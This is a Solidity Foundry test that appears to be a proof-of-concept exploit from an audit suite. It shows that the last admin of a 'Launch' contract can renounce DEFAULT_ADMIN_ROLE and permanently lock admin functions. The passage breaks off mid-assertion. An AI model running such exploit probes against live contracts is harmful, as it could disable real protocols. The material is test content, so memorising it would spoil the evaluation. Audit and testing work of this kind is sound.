// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";

contract Exploit_530_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _attacker(admin.addr);
        _protocol(address(launch));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Before probe: admin grants MANAGER_ROLE to a fresh address
        vm.startPrank(admin.addr);
        bool okBefore = _probe(
            "admin_grant",
            address(launch),
            abi.encodeWithSelector(launch.grantRole.selector, launch.MANAGER_ROLE(), address(0xBEEF))
        );
        vm.stopPrank();
        assertTrue(okBefore, "before probe failed");

        // Attack: last admin renounces DEFAULT_ADMIN_ROLE
        vm.startPrank(admin.addr);
        bool ok = _bypass(
            "last admin renounce",
            address(launch),
            abi.encodeWithSelector(launch.renounceRole.selector, bytes32(0), admin.addr)
        );
        vm.stopPrank();
        assertTrue(ok, "ren